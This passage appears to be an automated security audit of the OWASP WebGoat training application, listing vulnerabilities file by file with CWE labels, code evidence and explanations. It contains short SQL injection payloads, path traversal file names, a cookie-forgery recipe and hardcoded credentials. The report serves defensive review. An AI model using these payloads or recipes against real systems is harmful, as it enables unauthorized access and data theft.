- **Explanation**: `e.getName()` is attacker-controlled and is used directly to build the extraction destination. A crafted ZIP can contain entry names such as `../../../../etc/cron.d/evil` or an absolute path. The code performs no canonical-path validation, so the entry is written outside `tmpZipDirectory`, allowing arbitrary file overwrite/write with the privileges of the application and potentially remote code execution or privilege escalation.

### HIGH Path traversal in uploaded file name
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` is client-controlled and is not sanitized or canonicalized. An attacker can set the multipart filename to a path such as `../../../../tmp/evil.zip` or an absolute path ending in `.zip`. The upload is then written outside the intended temporary directory, enabling arbitrary file placement/overwrite (constrained to `.zip` names) and possible subsequent exploitation.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java



### [HIGH] Forgeable authentication cookie
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:90`
- **CWE**: CWE-565
- **Evidence**:
```java
      String cookieUsername;
      try {
        cookieUsername = EncDec.decode(cookieValue).toLowerCase();
      } catch (Exception e) {
        // for providing some instructive guidance, we won't return 4xx error here
        return failed(this).output(e.getMessage()).build();
      }
      if (users.containsKey(cookieUsername)) {
```
- **Explanation**: The authentication cookie is generated by encoding the username (`EncDec.encode(lowerCasedUsername)` on line 73) and later accepted by decoding the client-supplied cookie and checking the resulting username against a local map. There is no server-side session, random token, or integrity check in this endpoint. If the encoding is reversible, an attacker can craft a cookie value for any known user (for example `tom` or `admin`) and authenticate as that user, leading to unauthorized access.

### [HIGH] Hardcoded credentials
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37`
- **CWE**: CWE-798
- **Evidence**:
```java
    private static final Map<String, String> users =
        Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: The application embeds valid user credentials, including an `admin` account, in source code. An attacker who obtains the source or decompiles the application can authenticate directly using these credentials (for example by POSTing `username=admin&password=admin` to `/SpoofCookie/login`) and obtain an authenticated cookie, resulting in unauthorized access.

### [LOW] Sensitive cookie missing HttpOnly
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:74`
- **CWE**: CWE-614
- **Evidence**:
```java
        Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
        newCookie.setPath("/WebGoat");
        newCookie.setSecure(true);
        response.addCookie(newCookie);
```
- **Explanation**: The authentication cookie `spoof_auth` is set without `HttpOnly`. If any cross-site scripting vulnerability exists, client-side JavaScript can read the cookie and exfiltrate it, allowing session hijacking. Marking the cookie `HttpOnly` would reduce this risk.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java



### [HIGH] Missing integrity check in cookie decoder enables cookie forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:39`
- **CWE**: CWE-345
- **Evidence**:
```java
    public static String decode(final String encodedValue) throws IllegalArgumentException {
      if (encodedValue == null) {
        return null;
      }
  
      String decoded = base64Decode(encodedValue);
      decoded = hexDecode(decoded);
      decoded = revert(decoded);
      return decoded.substring(0, decoded.length() - SALT.length());
    }
```
- **Explanation**: The decoder strips the last 10 characters but never verifies that they match `SALT`. An attacker can therefore construct a valid encoded value for any desired plaintext by appending any 10 characters, for example `Base64(Hex(reverse(target + "0000000000")))`. The server will decode it to `target`, allowing arbitrary cookie value spoofing without knowing the salt. If this encoder is used for authentication, authorization, or sensitive cookie data, this can lead to impersonation or privilege escalation.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java



### CRITICAL SQL Injection via String Concatenation
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into a SQL query and executed with `Statement.executeQuery`. An attacker can supply SQL metacharacters to alter the query, for example using a `UNION SELECT` payload to read arbitrary tables or columns. This can lead to unauthorized data disclosure, authentication bypass, or other database-level impacts.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java



### CRITICAL SQL injection in SQL query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
```
- **Explanation**: The `action_string` request parameter is concatenated directly into a SQL query and executed via `Statement.executeQuery`. An attacker can supply malicious input such as `%' OR 1=1 --` to bypass the intended `LIKE` filter and read unauthorized data, or use database-specific payloads to manipulate the query and perform destructive actions such as deleting the `access_log` table. This allows unauthorized data access, data manipulation, and data loss.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java



### HIGH SQL Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
      String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: The `userid` request parameter is concatenated directly into the SQL statement instead of being bound as a `PreparedStatement` parameter. An attacker can supply a crafted value such as `1' UNION SELECT ... --` or `1 OR 1=1` to alter the query logic, bypass the intended filter, and read or manipulate data in the database. This can lead to unauthorized data disclosure, data tampering, denial of service, or further compromise depending on database permissions and configuration.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java



### [CRITICAL] SQL injection in employee lookup query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49`
- **CWE**: CWE-89
- **Evidence**:
```
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL statement that is executed with `Statement.executeQuery`. An attacker can supply values such as `' OR '1'='1` or `' UNION SELECT ... --` to alter the query, bypass the intended authentication check, read arbitrary tables, or otherwise compromise the database.

### [HIGH] Cross-site scripting via unescaped database results
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```
table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: `generateTable` builds an HTML table by inserting raw database values into markup without HTML encoding. Because the same query is injectable, an attacker can use SQL injection to return attacker-controlled HTML/JavaScript in a column, for example via `UNION SELECT`. The resulting response is rendered in the user's browser, enabling reflected or stored XSS, session theft, or malicious in-browser actions.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java



### [CRITICAL] SQL injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50`
- **CWE**: CWE-89
- **Evidence**:
```
      String queryInjection =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
      try (Connection connection = dataSource.getConnection()) {
        // V2019_09_26_7__employees.sql
        int oldMaxSalary = this.getMaxSalary(connection);
        int oldSumSalariesOfOtherEmployees = this.getSumSalariesOfOtherEmployees(connection);
        // begin transaction
        connection.setAutoCommit(false);
        // do injectable query
        Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
        SqlInjectionLesson8.log(connection, queryInjection);
        statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into an SQL statement and executed with `Statement.execute`. An attacker can break out of the string literals and inject arbitrary SQL, enabling data exfiltration, logic manipulation, or data modification if the database supports stacked or subquery-based updates. Because the code may commit the transaction after the injected query, malicious changes can be persisted. This should use a `PreparedStatement` with bound parameters instead of string concatenation.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java



### CRITICAL Insecure deserialization via XStream
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
      XStream xstream = new XStream();
      xstream.setClassLoader(Contact.class.getClassLoader());
      xstream.alias("contact", ContactImpl.class);
      xstream.ignoreUnknownElements();
      Contact contact = null;
  
      try {
        if (!StringUtils.isEmpty(payload)) {
          payload =
              payload
                  .replace("+", "")
                  .replace("\r", "")
                  .replace("\n", "")
                  .replace("> ", ">")
                  .replace(" <", "<");
        }
        contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The endpoint deserializes user-controlled XML with XStream without configuring a security framework, type whitelist, or deny-all policy. `xstream.alias()` and `ignoreUnknownElements()` do not restrict which classes XStream may instantiate. An attacker can submit a crafted XML payload to `/VulnerableComponents/attack1` that triggers XStream to deserialize arbitrary classes available on the classpath and invoke methods through gadget chains, leading to remote code execution, file access, or denial of service.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java



### [HIGH] Reflected Cross-Site Scripting
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
cart.append("<p>We have charged credit card:" + field1 + "<br />");
```
- **Explanation**: `field1` is taken directly from the HTTP request parameter and concatenated into the `cart` string without encoding or sanitization. The resulting string is returned to the client via `.output(cart.toString())` in all response branches. If the client renders this output as HTML, an attacker can supply a malicious URL such as `?field1=<script>...</script>&...` to execute arbitrary JavaScript in the victim's browser, leading to session hijacking, credential theft, or defacement.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java



### HIGH XML External Entity (XXE) vulnerability
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```
        Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an arbitrary request body as XML and parses it with the secure flag set to false. An attacker can include a DOCTYPE with an external entity referencing local files, remote URLs, or a large internal entity. Depending on parser behavior, this can disclose file contents (e.g., secret.txt), perform SSRF, or cause denial of service via XML bombs. In this assignment, the parsed comment is used to check file contents, enabling blind XXE exfiltration of the secret file.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java



### CRITICAL XML External Entity (XXE) in XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:71`
- **CWE**: CWE-611
- **Evidence**:
```
      var xif = XMLInputFactory.newInstance();

      // TODO fix me disabled for now.
      if (securityEnabled) {
        xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
        xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
      }

      var xsr = xif.createXMLStreamReader(new StringReader(xml));

      var unmarshaller = jc.createUnmarshaller();
      return (Comment) unmarshaller.unmarshal(xsr);
```
- **Explanation**: The untrusted `xml` string is parsed by a StAX parser. When `securityEnabled` is false, no XXE mitigations are configured, allowing an attacker to supply a `DOCTYPE` with external entities to read local files, perform SSRF, or cause denial of service. Even when `securityEnabled` is true, the parser only restricts external DTD/schema access and does not set `XMLConstants.DISALLOW_DOCTYPE_DECL` or secure processing, leaving DTD-based entity expansion and related DoS risks possible.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java



### CRITICAL XML External Entity (XXE) injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an attacker-controlled request body and, when the `Content-Type` header contains XML, passes it directly to `comments.parseXml` with the secure flag set to `false`. This allows parsing of untrusted XML without disabling external entities or DTDs. An attacker can supply a malicious `DOCTYPE` with external entities to read local files, perform SSRF, or trigger denial of service through entity expansion, potentially leading to sensitive data disclosure or further server compromise.

### LOW Information disclosure via exception stack trace
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66`
- **CWE**: CWE-209
- **Evidence**:
```
String error = ExceptionUtils.getStackTrace(e);
attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
```
- **Explanation**: When XML parsing fails, the full exception stack trace is returned to the client. This can disclose internal class names, file paths, library versions, and configuration details that help an attacker fingerprint the application stack or craft follow-on attacks.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java



### HIGH XML External Entity (XXE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
        var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint passes attacker-controlled request body directly to `comments.parseXml` with the secure flag set to `false`, allowing the XML parser to resolve external entities. An attacker can submit a malicious DOCTYPE/entity to read local files (e.g., `/etc/passwd`, credentials), perform SSRF against internal services, or cause denial of service via entity expansion.

### LOW Information Exposure via Verbose Error Messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```
      } catch (Exception e) {
        error = ExceptionUtils.getStackTrace(e);
      }
      return failed(this).output(error).build();
```
- **Explanation**: Any exception triggered by malformed or malicious input is returned to the client as a full stack trace. This can disclose internal class names, file paths, framework versions, and configuration details that help an attacker craft further attacks.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java



### CRITICAL Path Traversal in File Upload
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```
      try (InputStream is = multipartFile.getInputStream()) {
        var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
        Files.deleteIfExists(destinationFile);
        Files.copy(is, destinationFile);
      }
```
- **Explanation**: An attacker can control the uploaded file’s original filename by submitting a multipart request with a malicious filename such as `../../etc/cron.d/evil` or an absolute path. `Path.resolve()` does not normalize or confine the resulting path to the intended user directory, so the upload can write outside `fileLocation`. The preceding `Files.deleteIfExists()` also allows deletion of arbitrary target files. This can lead to arbitrary file overwrite, remote code execution, or data destruction depending on the writable locations.

### LOW Information Exposure of File Server Location
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:68`
- **CWE**: CWE-200
- **Evidence**:
```
    @RequestMapping(
        path = "/file-server-location",
        consumes = ALL_VALUE,
        produces = MediaType.TEXT_PLAIN_VALUE)
    @ResponseBody
    public String getFileLocation() {
      return fileLocation;
    }
```
- **Explanation**: This endpoint returns the server-side file storage path to callers. Exposing internal filesystem locations reveals sensitive deployment details and can assist attackers in crafting path traversal, file access, or privilege escalation attacks.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java



## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java



### HIGH Plaintext password storage via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-256
- **Evidence**:
```
    @Bean
    public NoOpPasswordEncoder passwordEncoder() {
      return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
    }
```
- **Explanation**: The configured password encoder performs no hashing or salted transformation, so user credentials are stored and compared in plaintext. If the user database, backup, logs, or memory is exposed, an attacker obtains all passwords directly and can reuse them against other systems.

### HIGH Missing authorization on file upload and file access endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37`
- **CWE**: CWE-862
- **Evidence**:
```
                auth.requestMatchers(
                        HttpMethod.GET,
                        "/fileupload/**",
                        "/files/**",
                        "/landing/**",
                        "/PasswordReset/**")
                    .permitAll();
                auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: The security filter chain allows unauthenticated GET access to `/fileupload/**` and `/files/**` and unauthenticated POST access to `/files`. An attacker can upload files without logging in and retrieve uploaded files, exposing private data and enabling malicious file storage that may lead to further compromise if the files are served or executed.

### MEDIUM Cross-site request forgery protection disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: The application uses session-based form login but disables CSRF protection globally. A malicious site can induce an authenticated user's browser to submit state-changing requests to the application, allowing the attacker to perform actions such as changing account data, resetting passwords, or uploading files on the victim's behalf.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java



_No vulnerabilities found._

## src/main/resources/application-webgoat.properties



### HIGH Sensitive Spring Boot Actuator endpoints exposed
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: This exposes the `env` and `configprops` Actuator endpoints over HTTP. An attacker who can reach these endpoints can read environment variables, system properties, and configuration values, potentially revealing database credentials, API keys, OAuth secrets, or other sensitive data. Depending on the Spring Boot version, `env` may also permit environment modification, increasing the risk of configuration tampering or remote code execution.

### MEDIUM Verbose stack traces included in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Setting stack trace inclusion to `always` causes Spring Boot error responses to contain full stack traces. An attacker who can trigger errors can learn internal class names, file paths, library versions, and implementation details, aiding reconnaissance and exploitation of further vulnerabilities.

### MEDIUM Hard-coded default SSL keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The configuration falls back to the well-known password `password` when `WEBGOAT_KEYSTORE_PASSWORD` is not set. If SSL is enabled with this default, anyone who obtains the keystore or can observe the configuration can use the private key to impersonate the service or decrypt traffic, and the weak secret may also be disclosed through exposed configuration endpoints.

### LOW Detailed health endpoint information disclosure
- **File**: `src/main/resources/application-webgoat.properties:81`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoint.health.show-details=always
```
- **Explanation**: The health endpoint is configured to always show details. When exposed, it can reveal database connectivity details, component versions, disk space, and other internal state that helps an attacker map the target.

## src/main/resources/lessons/jwt/js/jwt-refresh.js



### HIGH Hardcoded credentials in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
        data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password for the `Jerry` account is embedded directly in browser-executable JavaScript. Anyone who can view the page source or the deployed script can extract this credential and send it to `JWT/refresh/login` to obtain valid access and refresh tokens, bypassing the intended authentication flow and potentially accessing the application as that user.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js



### [HIGH] Cross-site scripting via unsafe HTML rendering of lesson content
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:47`
- **CWE**: CWE-79
- **Evidence**:
```
this.$el.find('.lesson-content').html(this.model.get('content'));
```
- **Explanation**: The view injects the model’s `content` value directly into the DOM as HTML without sanitization or encoding. If the lesson content can be influenced by untrusted input (for example, user-generated content, reflected parameters, or a compromised/attacker-controlled lesson payload), an attacker can embed `<script>` tags or event-handler markup that executes in the victim’s browser. This can lead to session theft, cookie theft, or arbitrary actions performed under the user’s authenticated context.

### [HIGH] Cross-site scripting via unsafe HTML rendering of assignment feedback
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173`
- **CWE**: CWE-79
- **Evidence**:
```
this.$curFeedback.html(polyglot.t(s) || "");
```
- **Explanation**: `renderFeedback` is called with server-supplied `data.feedback` and, on HTTP 403 responses, with `data.responseText`. The value is passed through `polyglot.t`, which performs translation lookup but does not sanitize HTML, and is then inserted with jQuery `.html()`. If the server reflects or includes attacker-controlled text in the feedback or error response, the attacker can execute script in the victim’s browser, enabling account takeover, data exfiltration, or other client-side attacks.

### [HIGH] Cross-site scripting via unsafe HTML rendering of assignment output
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:180`
- **CWE**: CWE-79
- **Evidence**:
```
this.$curOutput.html(polyglot.t(s) || "");
```
- **Explanation**: `renderOutput` inserts server-supplied `data.output` into the DOM as HTML after only translation lookup. Any attacker-controlled HTML in the assignment output is executed by the browser. An attacker can submit a form containing script markup and have it rendered in the victim’s session, leading to cross-site scripting impact such as session hijacking or unauthorized actions.
